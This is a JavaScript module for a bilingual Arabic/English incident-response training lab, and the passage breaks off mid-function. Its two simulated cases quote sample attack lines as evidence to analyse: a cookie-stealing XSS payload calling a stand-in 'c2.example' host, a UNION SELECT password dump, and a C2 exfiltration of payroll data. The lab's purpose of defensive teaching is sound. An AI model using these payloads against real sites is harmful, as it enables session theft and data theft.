import { el, clearElement } from '../core/dom.js';
import { createIcon, refreshIcons } from '../core/icons.js';
import { getLabsState, updateLabsState, grantUniqueReward } from '../core/dataStore.js';

const INCIDENT_CASES = [
  {
    id: 'inc-endpoint-c2',
    code: 'INC-2026-041',
    host: 'ACC-PC-18 (02:14)',
    severity: 'CRITICAL',
    severityTone: 'danger',
    classificationAr: 'تهريب بيانات عبر قناة تحكم C2',
    classificationEn: 'C2 Data Exfiltration',
    xp: 60,
    mitreChain: [
      { id: 'T1566.001', tacticAr: 'الوصول الأولي', tacticEn: 'Initial Access', nameAr: 'مرفق تصيد خبيث', nameEn: 'Spearphishing Attachment' },
      { id: 'T1059.003', tacticAr: 'التنفيذ', tacticEn: 'Execution', nameAr: 'تشغيل cmd من Word', nameEn: 'Windows Command Shell' },
      { id: 'T1041', tacticAr: 'تسريب البيانات', tacticEn: 'Exfiltration', nameAr: 'تهريب عبر قناة C2 (:4444)', nameEn: 'Exfiltration Over C2' }
    ],
    ar: {
      title: 'القضية 01: تسريب بيانات من جهاز موظف (C2 Beacon)',
      category: 'حوادث الأجهزة والشبكة',
      brief: 'الساعة 02:14 فجرًا: رصد نظام SIEM اتصالًا دوريًا مشبوهًا من جهاز المحاسبة (10.20.4.18) نحو عنوان خارجي غريب.',
      takeaways: [
        'لا تُطفئ الجهاز فورًا عند الاشتباه في اختراق نشط حتى لا تضيع أدلة الذاكرة (RAM).',
        'اعزل الجهاز عن الشبكة أولًا عبر EDR لمنع الحركة الجانبية.',
        'افحص حزم الشبكة والمنافذ غير القياسية (مثل 4444) لرصد قناة التحكم (C2).'
      ]
    },
    en: {
      title: 'Case 01: Workstation Data Exfiltration (C2 Beacon)',
      category: 'Endpoint & Network IR',
      brief: '02:14 AM: SIEM alerted on periodic outbound beacons from Accounting PC (10.20.4.18) to an unknown IP.',
      takeaways: [
        'Never power off an actively compromised host immediately—you will wipe volatile RAM artifacts.',
        'Isolate the workstation on the network first to halt lateral movement.',
        'Inspect packet telemetry and non-standard ports (4444) to identify C2 channels.'
      ]
    },
    steps: [
      {
        stageAr: 'المرحلة 1: الفرز الأولي (Triage)',
        stageEn: 'Stage 1: Alert Triage',
        artifactType: 'siem',
        artifactTitleAr: 'سجلات نظام SIEM وعمليات الجهاز',
        artifactTitleEn: 'SIEM Logs & Process Tree',
        logs: [
          { sev: 'WARN', text: '02:11:04 | host=ACC-PC-18 | proc=winword.exe spawned cmd.exe' },
          { sev: 'CRIT', text: '02:12:19 | host=ACC-PC-18 | proc=svchost_upd.exe (unsigned) -> 198.51.100.77:4444' },
          { sev: 'CRIT', text: '02:14:02 | host=ACC-PC-18 | outbound_bytes=48.2MB (off-hours leak)' }
        ],
        promptAr: 'العملية غير الموقّعة `svchost_upd.exe` لا تزال تعمل في الذاكرة (RAM) وترسل بيانات للخارج. ما أول إجراء احترافي؟',
        promptEn: 'Unsigned process `svchost_upd.exe` is still running in RAM and exfiltrating data. What is your first action?',
        options: [
          { ar: 'فصل كابل الكهرباء وإعادة تشغيل الجهاز فورًا', en: 'Pull power plug and reboot immediately', scoreDelta: -20, correct: false, feedbackAr: 'قرار غير مثالي: إعادة التشغيل مسحت أدلة الذاكرة العشوائية (RAM) قبل حفظها!', feedbackEn: 'Suboptimal: Rebooting wiped volatile RAM evidence before capture.' },
          { ar: 'عزل الجهاز عن الشبكة عبر أداة EDR مع إبقائه يعمل لحفظ أدلة الـ RAM', en: 'Network-isolate host via EDR while keeping RAM alive for forensics', scoreDelta: 0, correct: true, feedbackAr: 'ممتاز! العزل الشبكي أوقف التسريب فورًا وحفظ كل الأدلة في الذاكرة للفحص.', feedbackEn: 'Spot on! Network isolation halted exfiltration while preserving RAM artifacts.' },
          { ar: 'تجاهل التنبيه حتى يبدأ الدوام الصباحي', en: 'Ignore alert until morning shift', scoreDelta: -30, correct: false, feedbackAr: 'خطر كبير: التأخير يمنح المهاجم وقتًا للتوسع نحو الخوادم المالية.', feedbackEn: 'Critical risk: Delaying lets the attacker pivot laterally.' }
        ]
      },
      {
        stageAr: 'المرحلة 2: تحليل حزم الشبكة (Mini Wireshark)',
        stageEn: 'Stage 2: Packet Inspection',
        artifactType: 'packets',
        artifactTitleAr: 'التقاط حزم الشبكة (استخدم الفلتر واضغط على كل حزمة لفحص محتواها)',
        artifactTitleEn: 'Captured Network Frames (Filter and click each frame to inspect payload)',
        packets: [
          { no: 1, src: '10.20.4.18', dst: '10.20.0.53', proto: 'DNS', port: '53', info: 'Standard query A internal.corp', payload: 'Query: internal.corp -> 10.20.0.10 (Normal corporate DNS)' },
          { no: 2, src: '10.20.4.18', dst: '203.0.113.10', proto: 'TLSv1.3', port: '443', info: 'Encrypted HTTPS session', payload: 'TLS Application Data [Encrypted Ciphertext] (Authorized Cloud Backup)' },
          { no: 3, src: '10.20.4.18', dst: '198.51.100.77', proto: 'TCP', port: '4444', info: 'Outbound Stream (48.2MB)', payload: 'POST /gate HTTP/1.1 | Host: 198.51.100.77:4444 | Body: payroll_2026.zip (C2 Exfiltration!)' },
          { no: 4, src: '10.20.4.18', dst: '10.20.0.12', proto: 'SMB', port: '445', info: 'File share read request', payload: 'SMB2 Read Request \\\\fileserver\\shared\\templates' }
        ],
        iocPacketNo: 3,
        promptAr: 'افحص الحزم بالأعلى وحدد: ما هو مؤشر الاختراق (IOC) الحقيقي الذي يجب حظره على الجدار الناري؟',
        promptEn: 'Inspect the frames above: which IOC is the malicious C2 channel to block?',
        options: [
          { ar: 'حزمة 1: خادم DNS الداخلي 10.20.0.53:53', en: 'Frame 1: Internal DNS 10.20.0.53:53', scoreDelta: -20, correct: false, feedbackAr: 'خطأ: حظر DNS الداخلي سيعطل الشبكة عن جميع الموظفين!', feedbackEn: 'Wrong: Blocking internal DNS breaks name resolution across the office.' },
          { ar: 'حزمة 3: العنوان 198.51.100.77 عبر المنفذ غير القياسي 4444', en: 'Frame 3: External IP 198.51.100.77 on port 4444', scoreDelta: 0, correct: true, feedbackAr: 'تشخيص دقيق! الحزمة رقم 3 تهرب ملف payroll_2026.zip إلى عنوان خارجي عبر المنفذ 4444.', feedbackEn: 'Exact match! Frame 3 exfiltrates payroll_2026.zip over raw TCP port 4444.' },
          { ar: 'حزمة 2: اتصال TLS 1.3 على المنفذ 443', en: 'Frame 2: TLS 1.3 on port 443', scoreDelta: -10, correct: false, feedbackAr: 'المنفذ 443 هنا للنسخ الاحتياطي السليم؛ التسريب يحدث في الحزمة 3.', feedbackEn: 'Frame 2 is legitimate backup; the leak is in Frame 3.' }
        ]
      },
      {
        stageAr: 'المرحلة 3: الاحتواء الشامل (Containment)',
        stageEn: 'Stage 3: Full Containment',
        artifactType: 'siem',
        artifactTitleAr: 'تقرير الفحص الجنائي المبدئي',
        artifactTitleEn: 'Preliminary Triage Findings',
        logs: [
          { sev: 'INFO', text: 'SHA-256(svchost_upd.exe) = e9a1c4...7b22 (Known Trojan Dropper)' },
          { sev: 'WARN', text: 'User: accountant_03 (had local admin privileges!)' },
          { sev: 'WARN', text: 'Phishing email found: invoice_urgent.docm' }
        ],
        promptAr: 'المهاجم استغل مرفق بريد وحصل على جلسة حساب المحاسب. ما خطوة الاحتواء المتكاملة الصحيحة؟',
        promptEn: 'The attacker compromised accountant_03 via an email macro. What is the complete containment step?',
        options: [
          { ar: 'حظر 198.51.100.77 + تعليق جلسات accountant_03 وتغيير كلمة السر + فحص باقي الأجهزة ببصمة SHA-256', en: 'Block 198.51.100.77 + revoke accountant_03 sessions + hunt SHA-256 across fleet', scoreDelta: 0, correct: true, feedbackAr: 'عمل احترافي متكامل! أغلقت الاتصال وأبطلت الجلسات وفحصت باقي الأجهزة.', feedbackEn: 'Textbook response! Cut C2, invalidated stolen tokens, and swept the fleet.' },
          { ar: 'حذف الإيميل فقط وترك الحساب والجهاز متصلين', en: 'Delete phishing email only and leave account active', scoreDelta: -25, correct: false, feedbackAr: 'غير كافٍ: الملف الخبيث نُفّذ بالفعل وحذف الإيميل وحده لا يطرد المهاجم.', feedbackEn: 'Insufficient: Malware already ran; deleting the email does not evict persistence.' },
          { ar: 'إعطاء كل الموظفين صلاحية Local Admin', en: 'Grant Local Admin rights to all staff', scoreDelta: -25, correct: false, feedbackAr: 'كارثة أمنية تسهّل انتشار البرمجيات الخبيثة.', feedbackEn: 'Security mistake that drastically increases malware blast radius.' }
        ]
      },
      {
        stageAr: 'المرحلة 4: التحصين ومنع التكرار (Hardening)',
        stageEn: 'Stage 4: Post-Incident Hardening',
        artifactType: 'siem',
        artifactTitleAr: 'فجوات الأمان المكتشفة بعد الحادث',
        artifactTitleEn: 'Root-Cause Security Gaps',
        logs: [
          { sev: 'WARN', text: 'Gap 1: Macros enabled in Office attachments from external senders' },
          { sev: 'WARN', text: 'Gap 2: Unrestricted outbound traffic on port 4444' },
          { sev: 'WARN', text: 'Gap 3: No MFA enforced on user account' }
        ],
        promptAr: 'لإغلاق الحادث نهائيًا ومنع تكراره، أي حزمة ضوابط وقائية توصي بتطبيقها؟',
        promptEn: 'To close the incident permanently, which defensive controls do you enforce?',
        options: [
          { ar: 'تطبيق أقل صلاحية (Least Privilege) + حظر المنافذ الخارجة غير اللازمة + تعطيل Macros + تفعيل MFA', en: 'Enforce Least Privilege + Egress filtering + Block Macros + Enable MFA', scoreDelta: 0, correct: true, feedbackAr: 'دفاع متعدد الطبقات مثالي! أغلقت ثغرة الدخول ومنعت الصلاحيات الواسعة.', feedbackEn: 'Ideal Defense-in-Depth! Closed initial access, privilege abuse, and rogue egress.' },
          { ar: 'منع الموظفين من استخدام البريد الإلكتروني نهائيًا', en: 'Shut down corporate email completely', scoreDelta: -15, correct: false, feedbackAr: 'هذا يضرب التوافر ويعطل العمل بدل تأمينه.', feedbackEn: 'Breaks Availability instead of securing workflows.' },
          { ar: 'الاعتماد على كلمة مرور من 6 أرقام فقط', en: 'Rely on 6-digit passwords only', scoreDelta: -20, correct: false, feedbackAr: 'ضعيف جدًا وسهل الكسر بالتخمين.', feedbackEn: 'Far too weak against automated guessing.' }
        ]
      }
    ]
  },
  {
    id: 'inc-web-breach',
    code: 'INC-2026-042',
    host: 'WEB-APP-01 (14:08)',
    severity: 'HIGH',
    severityTone: 'amber',
    classificationAr: 'استغلال تطبيق ويب (SQLi + Stored XSS)',
    classificationEn: 'Web Exploitation (SQLi + Stored XSS)',
    xp: 60,
    mitreChain: [
      { id: 'T1190', tacticAr: 'اختراق التطبيق', tacticEn: 'Initial Access', nameAr: 'استغلال واجهة عامة (SQLi)', nameEn: 'Exploit Public-Facing App' },
      { id: 'T1059.007', tacticAr: 'تنفيذ بالمتصفح', tacticEn: 'Execution', nameAr: 'حقن سكربت (Stored XSS)', nameEn: 'JavaScript Browser Exec' },
      { id: 'T1539', tacticAr: 'سرقة الجلسات', tacticEn: 'Credential Access', nameAr: 'استهداف كوكيز الدخول', nameEn: 'Steal Web Session Cookie' }
    ],
    ar: {
      title: 'القضية 02: اختراق تطبيق الويب وواجهة الـ API',
      category: 'حوادث تطبيقات الويب',
      brief: 'اشتكى مستخدمون من ظهور نوافذ غريبة في صفحة البحث مع ارتفاع مفاجئ في أخطاء قاعدة البيانات (HTTP 500).',
      takeaways: [
        'أخطاء SQL المتكررة مع رموز مثل UNION SELECT في السجلات تعني محاولة SQLi نشطة.',
        'ظهور <script> أو onerror= في الطلبات يشير إلى هجوم XSS يستهدف الزوار.',
        'احتواء حوادث الويب يجمع بين تفعيل WAF فورًا وترقيع الكود (Prepared Statements + Escaping).'
      ]
    },
    en: {
      title: 'Case 02: Web App & API Exploitation',
      category: 'Web Application IR',
      brief: 'Users report strange popups on search alongside a sudden spike in database HTTP 500 errors.',
      takeaways: [
        'Repeated HTTP 500 errors with UNION SELECT in logs signal active SQL Injection.',
        '<script> or onerror= payloads indicate XSS targeting visitors.',
        'Web IR pairs immediate WAF blocking with root-cause code fixes.'
      ]
    },
    steps: [
      {
        stageAr: 'المرحلة 1: قراءة سجلات الخادم (Access Logs)',
        stageEn: 'Stage 1: Inspect Web Access Logs',
        artifactType: 'siem',
        artifactTitleAr: 'سجلات خادم الويب (Nginx Access Log)',
        artifactTitleEn: 'Web Server Logs (Nginx)',
        logs: [
          { sev: 'INFO', text: '192.0.2.15   | GET /products?cat=laptops -> 200 OK' },
          { sev: 'CRIT', text: "203.0.113.88 | GET /products?cat=1' UNION SELECT 1,pass FROM users-- -> 500 ERR" },
          { sev: 'CRIT', text: '203.0.113.88 | POST /comment body="<img src=x onerror=fetch(...)>" -> 201 OK' }
        ],
        promptAr: 'بناءً على سطور السجل بالأعلى، ما الثغرتان اللتان يحاول العنوان `203.0.113.88` استغلالهما؟',
        promptEn: 'Based on the logs above, which two vulnerabilities is `203.0.113.88` exploiting?',
        options: [
          { ar: 'ثغرة حقن SQL (SQLi) في البحث + ثغرة XSS في التعليقات', en: 'SQL Injection (SQLi) in search + XSS in comments', scoreDelta: 0, correct: true, feedbackAr: 'تحليل سليم 100%! السطر الثاني يحقن SQL، والثالث يحقن XSS لسرقة الجلسات.', feedbackEn: '100% accurate! Line 2 attempts SQLi and Line 3 stores an XSS payload.' },
          { ar: 'هجوم DDoS فقط وتعطل كابل الإنترنت', en: 'DDoS flood only', scoreDelta: -20, correct: false, feedbackAr: 'انظر للحمولات داخل الطلبات: وجود UNION SELECT و<img onerror> واضح جدًا.', feedbackEn: 'Inspect the payloads carefully: UNION SELECT and <img onerror> show SQLi + XSS.' },
          { ar: 'تحديث روتيني من Googlebot', en: 'Routine Googlebot search indexing', scoreDelta: -25, correct: false, feedbackAr: 'غير صحيح! محركات البحث لا ترسل أوامر استخراج كلمات المرور.', feedbackEn: 'Incorrect! Search crawlers never send password-dumping SQL or XSS.' }
        ]
      },
      {
        stageAr: 'المرحلة 2: فحص حزم وترويسات الطلب',
        stageEn: 'Stage 2: Header & Session Inspection',
        artifactType: 'packets',
        artifactTitleAr: 'الحزم الملتقطة بين الـ Reverse Proxy وخادم التطبيق',
        artifactTitleEn: 'Captured Frames (Reverse Proxy to Upstream App)',
        packets: [
          { no: 1, src: '192.0.2.15', dst: '10.10.1.8', proto: 'HTTPS', port: '443', info: 'GET /api/me (Valid Session)', payload: 'Cookie: sid=98ac12f; HttpOnly; Secure; SameSite=Strict' },
          { no: 2, src: '203.0.113.88', dst: '10.10.1.8', proto: 'HTTP/WAF', port: '8080', info: 'POST /comment (Upstream Body)', payload: 'Body: <img src=x onerror=fetch("https://c2.example?k="+document.cookie)>' },
          { no: 3, src: '10.10.1.8', dst: '10.10.2.20', proto: 'MYSQL', port: '3306', info: 'Query String Concatenation', payload: "SELECT * FROM products WHERE cat='1' UNION SELECT 1,pass FROM users--'" }
        ],
        iocPacketNo: 2,
        promptAr: 'افحص الحزمة رقم 2: لماذا استطاع سارق الـ XSS قراءة `document.cookie` لو لم يكن الكوكي محميًا؟',
        promptEn: 'Inspect Frame 2: why could an XSS script read `document.cookie` on an unprotected session?',
        options: [
          { ar: 'بسبب غياب علم HttpOnly من الكوكي وغياب ترويسة CSP', en: 'Because HttpOnly cookie flag and CSP header were missing', scoreDelta: 0, correct: true, feedbackAr: 'ممتاز! علم HttpOnly يمنع JavaScript تمامًا من قراءة كوكي الجلسة.', feedbackEn: 'Exactly! HttpOnly blocks JS from reading session cookies, and CSP restricts outbound scripts.' },
          { ar: 'بسبب نوع الخط المستخدم في الصفحة', en: 'Because of the website font family', scoreDelta: -15, correct: false, feedbackAr: 'الخطوط لا علاقة لها بحماية الجلسات في المتصفح.', feedbackEn: 'Fonts have nothing to do with cookie security.' },
          { ar: 'لأن قاعدة البيانات تعمل على المنفذ 3306', en: 'Because the database runs on port 3306', scoreDelta: -15, correct: false, feedbackAr: 'المنفذ 3306 خاص بقاعدة البيانات الخلفية وليس بكوكيز المتصفح.', feedbackEn: 'Port 3306 is unrelated to browser `document.cookie` access.' }
        ]
      },
      {
        stageAr: 'المرحلة 3: الاحتواء الفوري (Emergency Mitigation)',
        stageEn: 'Stage 3: Emergency Mitigation',
        artifactType: 'siem',
        artifactTitleAr: 'حالة الحادث قبل التدخل',
        artifactTitleEn: 'Current Incident Status',
        logs: [
          { sev: 'CRIT', text: 'Stored XSS comment #812 still visible on /products' },
          { sev: 'WARN', text: 'WAF currently set to Detection-Only mode' },
          { sev: 'WARN', text: '3 admin sessions may have viewed the infected comment' }
        ],
        promptAr: 'ما أسرع خطوة احتواء لحماية الزوار والمديرين فورًا لحين تعديل الكود؟',
        promptEn: 'What is the fastest containment action to protect users while developers patch the code?',
        options: [
          { ar: 'تفعيل وضع الحظر في WAF + حذف التعليق المصاب #812 + تدوير جلسات المديرين', en: 'Switch WAF to Blocking + purge comment #812 + rotate admin sessions', scoreDelta: 0, correct: true, feedbackAr: 'قرار احتواء ممتاز! أوقفت الاستغلال المستمر وأبطلت أي جلسة ربما تسرّبت.', feedbackEn: 'Great containment! Stopped ongoing attacks and invalidated hijacked sessions.' },
          { ar: 'ترك التعليق المصاب حتى نهاية الأسبوع', en: 'Leave infected comment live until weekend', scoreDelta: -25, correct: false, feedbackAr: 'خطر: كل زائر يفتح الصفحة الآن سيتعرض لتنفيذ السكربت الضار.', feedbackEn: 'Dangerous: every visitor opening the page executes the malicious script.' },
          { ar: 'حذف قاعدة بيانات المنتجات كلها', en: 'Drop the entire products database', scoreDelta: -25, correct: false, feedbackAr: 'حذف البيانات يدمر التوافر (Availability) بلا داعٍ.', feedbackEn: 'Unnecessarily destroys Availability and data.' }
        ]
      },
      {
        stageAr: 'المرحلة 4: الترقيع الجذري للكود (Root-Cause Fix)',
        stageEn: 'Stage 4: Permanent Code Remediation',
        artifactType: 'siem',
        artifactTitleAr: 'مراجعة الكود الخلفي والأمامي',
        artifactTitleEn: 'Backend & Frontend Review',
        logs: [
          { sev: 'WARN', text: 'Backend: "SELECT * FROM products WHERE cat=\'" + req.query.cat + "\'"' },
          { sev: 'WARN', text: 'Frontend: element.innerHTML = comment.body' }
        ],
        promptAr: 'كيف يغلق المطورون الثغرتين من الجذور قبل إعادة النشر؟',
        promptEn: 'How should developers permanently patch both vulnerabilities before redeploying?',
        options: [
          { ar: 'استخدام Prepared Statements في SQL + عرض التعليقات بـ textContent مع CSP و HttpOnly', en: 'Use SQL Prepared Statements + render via textContent with CSP & HttpOnly', scoreDelta: 0, correct: true, feedbackAr: 'حل جذري احترافي 100%! بذلك تنغلق ثغرتا SQLi و XSS نهائيًا.', feedbackEn: '100% solid remediation! Both SQLi and XSS are permanently closed.' },
          { ar: 'إضافة تنبيه يطلب من المستخدم عدم كتابة رموز', en: 'Ask users politely not to type symbols', scoreDelta: -25, correct: false, feedbackAr: 'المهاجم يتجاهل التنبيهات ويرسل الطلبات مباشرة للخادم.', feedbackEn: 'Attackers bypass frontend prompts and send requests straight to the server.' },
          { ar: 'حفظ كلمات المرور في Base64', en: 'Encode passwords with Base64', scoreDelta: -20, correct: false, feedbackAr: 'Base64 ترميز سهل الفك ولا يحل مشاكل SQLi أو XSS.', feedbackEn: 'Base64 does not prevent SQLi or XSS.' }
        ]
      }
    ]
  }
];

function loadSocState() {
  return { key: 'socCases', data: getLabsState().socCases };
}

function saveSocState(_key, data) {
  updateLabsState((labs) => {
    labs.socCases = data;
  });
}

export function createSocIncidentLab({ lang = 'ar', onStateChange } = {}) {
  const isAr = lang === 'ar';
  const nextArrow = isAr ? 'arrow-left' : 'arrow-right';
  let activeCaseId = INCIDENT_CASES[0].id;
  let stepIdx = 0;
  let score = 100;
  let selectedOptionIdx = null;
  let selectedPacketNo = 1;
  let pktFilter = 'all';
  let completedScreen = false;
  let analystSeverity = '';
  let analystNotes = '';
  const decisionLog = [];

  const root = el('div', { className: 'soc-lab-root', dir: isAr ? 'rtl' : 'ltr' });

  const resetCaseRun = (newCaseId = activeCaseId) => {
    activeCaseId = newCaseId;
    stepIdx = 0;
    score = 100;
    selectedOptionIdx = null;
    selectedPacketNo = 1;
    pktFilter = 'all';
    completedScreen = false;
    analystSeverity = '';
    analystNotes = '';
    decisionLog.length = 0;
    draw();
  };

  const draw = () => {
    clearElement(root);
    const { key: storageKey, data: socData } = loadSocState();
    const activeCase = INCIDENT_CASES.find((c) => c.id === activeCaseId) || INCIDENT_CASES[0];
    const caseInfo = activeCase[lang] || activeCase.ar;
    const isCaseSolved = socData.solvedIds.includes(activeCase.id);

    const alertQueueBar = el(
      'div',
      { className: 'soc-alert-queue' },
      el(
        'div',
        { className: 'cyber-card__header' },
        el('strong', { className: 'ret-section-heading' }, isAr ? 'طابور تنبيهات مركز العمليات (SIEM Queue)' : 'SIEM Alert Queue'),
        el('span', { className: 'cyber-badge cyber-badge--cyan' }, isAr ? `${socData.solvedIds.length}/${INCIDENT_CASES.length} مُحتواة` : `${socData.solvedIds.length}/${INCIDENT_CASES.length} Contained`)
      ),
      el(
        'div',
        { className: 'soc-queue-strip' },
        INCIDENT_CASES.map((c) => {
          const solved = socData.solvedIds.includes(c.id);
          return el(
            'button',
            {
              type: 'button',
              className: c.id === activeCase.id ? 'soc-q-pill soc-q-pill--active' : 'soc-q-pill',
              onClick: () => resetCaseRun(c.id)
            },
            el('span', { className: `cyber-badge cyber-badge--${solved ? 'success' : c.severityTone}` }, solved ? (isAr ? 'مُحتوى ✓' : 'CONTAINED ✓') : c.severity),
            el('bdi', { dir: 'ltr', className: 'text-mono' }, c.code),
            el('bdi', { dir: 'ltr', className: 'ret-note-text text-mono' }, c.host)
          );
        })
      )
    );

    const caseCards = el(
      'div',
      { className: 'soc-case-grid', role: 'tablist' },
      INCIDENT_CASES.map((c) => {
        const cInfo = c[lang] || c.ar;
        const active = c.id === activeCase.id;
        const done = socData.solvedIds.includes(c.id);
        const best = socData.bestScores[c.id];
        return el(
          'button',
          {
            type: 'button', role: 'tab', 'aria-selected': active ? 'true' : 'false',
            className: active ? 'soc-case-card soc-case-card--active' : 'soc-case-card',
            onClick: () => resetCaseRun(c.id)
          },
          el('div', { className: 'soc-case-card__top' }, el('div', { className: 'cluster' }, el('bdi', { dir: 'ltr', className: 'cyber-badge cyber-badge--cyan text-mono' }, c.code), el('span', { className: `cyber-badge cyber-badge--${c.severityTone} soc-tip`, title: c.severity === 'CRITICAL' ? (isAr ? 'حرج: يتطلب عزلًا واحتواءً فوريًا' : 'Critical: Immediate containment required') : (isAr ? 'عالي: خطر نشط يستدعي التحقيق' : 'High: Active risk requiring triage'), 'data-tip': c.severity === 'CRITICAL' ? (isAr ? 'حرج: تدخل فوري' : 'Immediate action') : (isAr ? 'عالي: خطر نشط' : 'Active risk') }, c.severity)), done ? el('span', { className: 'cyber-badge cyber-badge--success' }, `${best ?? 100}% ✓`) : el('bdi', { dir: 'ltr', className: 'cyber-badge cyber-badge--purple text-mono' }, `+${c.xp} XP`)),
          el('strong', { className: 'soc-case-card__title' }, cInfo.title),
          el('span', { className: 'ret-note-text' }, cInfo.brief)
        );
      })
    );

    if (completedScreen) {
      const sevBonusOk = analystSeverity === activeCase.severity;
      const finalScore = Math.max(0, score);
      const grade = finalScore >= 90 ? 'S' : finalScore >= 75 ? 'A' : 'B';
      const rightDecisions = decisionLog.filter((d) => d.correct).length;
      root.append(
        alertQueueBar,
        caseCards,
        el(
          'section',
          { className: 'cyber-card soc-closure-card' },
          el('div', { className: 'soc-closure-head' }, el('div', { className: 'soc-closure-icon' }, createIcon('shield-check')), el('div', {}, el('span', { className: 'cyber-badge cyber-badge--success' }, isAr ? 'تم إغلاق الحادث بنجاح' : 'Incident Closed & Secured'), el('h3', { className: 'ret-page-title', style: { marginTop: '0.35rem' } }, caseInfo.title)), el('div', { className: 'soc-grade-pill' }, el('span', { className: 'ret-note-text' }, isAr ? 'التقييم' : 'Grade'), el('strong', { className: 'text-mono' }, `${grade} (${finalScore}%)`))),
          el(
            'div',
            { className: 'prof-lab-stats' },
            el('div', { className: 'prof-lab-stat' }, el('span', { className: 'ret-note-text' }, isAr ? 'دقة القرارات' : 'Decision Accuracy'), el('strong', { className: 'text-mono', dir: 'ltr' }, `${rightDecisions}/${decisionLog.length}`)),
            el('div', { className: 'prof-lab-stat' }, el('span', { className: 'ret-note-text' }, isAr ? 'تصنيف الخطورة' : 'Severity Triage'), el('strong', {}, analystSeverity ? (sevBonusOk ? (isAr ? `دقيق (${activeCase.severity}) ✓` : `Accurate (${activeCase.severity}) ✓`) : `${analystSeverity} / ${activeCase.severity}`) : (isAr ? 'مُعتمد' : 'Logged')))
          ),
          el(
            'div',
            {},
            el('strong', { className: 'ret-section-heading', style: { display: 'block', marginBottom: '0.5rem' } }, isAr ? 'خريطة سلسلة الهجوم (MITRE ATT&CK):' : 'MITRE ATT&CK Kill-Chain Mapping:'),
            el(
              'div',
              { className: 'soc-mitre-strip' },
              activeCase.mitreChain.map((m) =>
                el(
                  'div',
                  { className: 'soc-mitre-step' },
                  el('span', { className: 'text-mono', dir: 'ltr' }, `${m.id} · ${isAr ? m.tacticAr : m.tacticEn}`),
                  el('strong', {}, isAr ? m.nameAr : m.nameEn)
                )
              )
            )
          ),
          analystNotes.trim()
            ? el('div', { className: 'lab-clue-note' }, el('strong', {}, isAr ? 'ملاحظات المحلل: ' : 'Analyst Notes: '), analystNotes)
            : null,
          el('div', { className: 'p2-writeup-box' }, el('strong', { className: 'p2-writeup-title' }, isAr ? 'أهم الدروس المستفادة من هذه القضية:' : 'Key Lessons Learned:'), el('ul', { className: 'attack-defense-list' }, caseInfo.takeaways.map((tk) => el('li', {}, tk)))),
          el('div', { className: 'soc-timeline-list' }, decisionLog.map((d, i) => el('div', { className: d.correct ? 'soc-tl-row soc-tl-row--ok' : 'soc-tl-row soc-tl-row--warn' }, createIcon(d.correct ? 'check' : 'info'), el('span', {}, `${i + 1}. ${d.stage}: `), el('strong', {}, d.choice)))),
          el('div', { className: 'cyber-card__footer' }, el('span', { className: 'cyber-badge cyber-badge--purple' }, isCaseSolved ? (isAr ? `مكتملة ✓ (+${activeCase.xp} XP)` : `Solved ✓ (+${activeCase.xp} XP)`) : `+${activeCase.xp} XP`), el('div', { className: 'cluster' }, el('button', { type: 'button', className: 'cyber-btn cyber-btn--ghost ret-btn', onClick: () => resetCaseRun(activeCase.id) }, createIcon('play'), el('span', {}, isAr ? 'إعادة التحقيق' : 'Replay Case')), el('button', { type: 'button', className: 'cyber-btn cyber-btn--primary ret-btn', onClick: () => { const nextCase = INCIDENT_CASES.find((c) => c.id !== activeCase.id) || INCIDENT_CASES[0]; resetCaseRun(nextCase.id); } }, el('span', {}, isAr ? 'الانتقال للقضية التالية' : 'Next Incident Case'), createIcon(nextArrow))))
        )
      );
      refreshIcons();
      return;
    }

    const step = activeCase.steps[stepIdx] || activeCase.steps[0];
    const hasAnswered = selectedOptionIdx !== null;
    const chosenObj = hasAnswered ? step.options[selectedOptionIdx] : null;
    const scoreColor = score >= 85 ? '#10e88a' : score >= 60 ? '#ffb800' : '#ff4d6d';

    let artifactBody = null;
    if (step.artifactType === 'packets' && step.packets) {
      const filters = [
        { id: 'all', label: 'all' },
        { id: 'dns', label: 'dns' },
        { id: 'tls', label: 'tls / 443' },
        { id: 'http', label: 'http / tcp.port != 443' },
        { id: 'db', label: 'smb / mysql' }
      ];
      const visiblePackets = step.packets.filter((pkt) => {
        if (pktFilter === 'all') return true;
        if (pktFilter === 'dns') return pkt.proto.includes('DNS');
        if (pktFilter === 'tls') return pkt.proto.includes('TLS') || pkt.port === '443';
        if (pktFilter === 'http') return pkt.proto.includes('HTTP') || pkt.port === '4444';
        if (pktFilter === 'db') return pkt.proto.includes('SMB') || pkt.proto.includes('MYSQL');
        return true;
      });
      const selPkt = visiblePackets.find((p) => p.no === selectedPacketNo) || visiblePackets[0] || step.packets[0];

      artifactBody = el(
        'div',
        { className: 'soc-wireshark-box' },
        el(
          'div',
          { className: 'soc-filter-bar', dir: 'ltr' },
          el('span', { className: 'ret-note-text text-mono' }, 'Display Filter:'),
          filters.map((f) =>
            el(
              'button',
              {
                type: 'button',
                className: pktFilter === f.id ? 'cyber-btn cyber-btn--secondary cyber-btn--sm text-mono' : 'cyber-btn cyber-btn--ghost cyber-btn--sm text-mono',
                onClick: () => { pktFilter = f.id; draw(); }
              },
              f.label
            )
          )
        ),
        el(
          'div',
          { className: 'soc-pkt-table', dir: 'ltr' },
          visiblePackets.length === 0
            ? el('p', { className: 'ret-note-text text-mono', style: { padding: '0.6rem' } }, '(0 frames match this display filter)')
            : visiblePackets.map((pkt) => {
                const isSel = pkt.no === selPkt.no;
                const revealIoc = hasAnswered && pkt.no === step.iocPacketNo;
                return el(
                  'button',
                  {
                    type: 'button',
                    className: isSel ? 'soc-pkt-row soc-pkt-row--active text-mono' : revealIoc ? 'soc-pkt-row soc-pkt-row--warn text-mono' : 'soc-pkt-row text-mono',
                    onClick: () => { selectedPacketNo = pkt.no; draw(); }
                  },
                  el('span', { className: 'soc-pkt-no' }, `#${pkt.no}`),
                  el('span', { className: 'soc-pkt-proto' }, pkt.proto),
                  el('span', { className: 'soc-pkt-addr' }, `${pkt.src} -> ${pkt.dst}:${pkt.port}`),
                  el('span', { className: 'soc-pkt-info' }, pkt.info)
                );
              })
        ),
        el('div', { className: 'soc-pkt-payload' }, el('span', { className: 'ret-note-text' }, isAr ? `محتوى الحزمة #${selPkt.no}:` : `Frame #${selPkt.no} Payload:`), el('pre', { className: 'arsenal-code text-mono', dir: 'ltr' }, selPkt.payload))
      );
    } else if (step.logs) {
      const sevMap = {
        CRIT: isAr ? 'حرج: تهديد نشط يتطلب عزلًا فوريًا' : 'Critical active threat',
        WARN: isAr ? 'تحذير: نشاط مشبوه يحتاج فحصًا' : 'Suspicious warning event',
        INFO: isAr ? 'معلومة: سجل نظامي للمتابعة' : 'Informational system log'
      };
      artifactBody = el(
        'div',
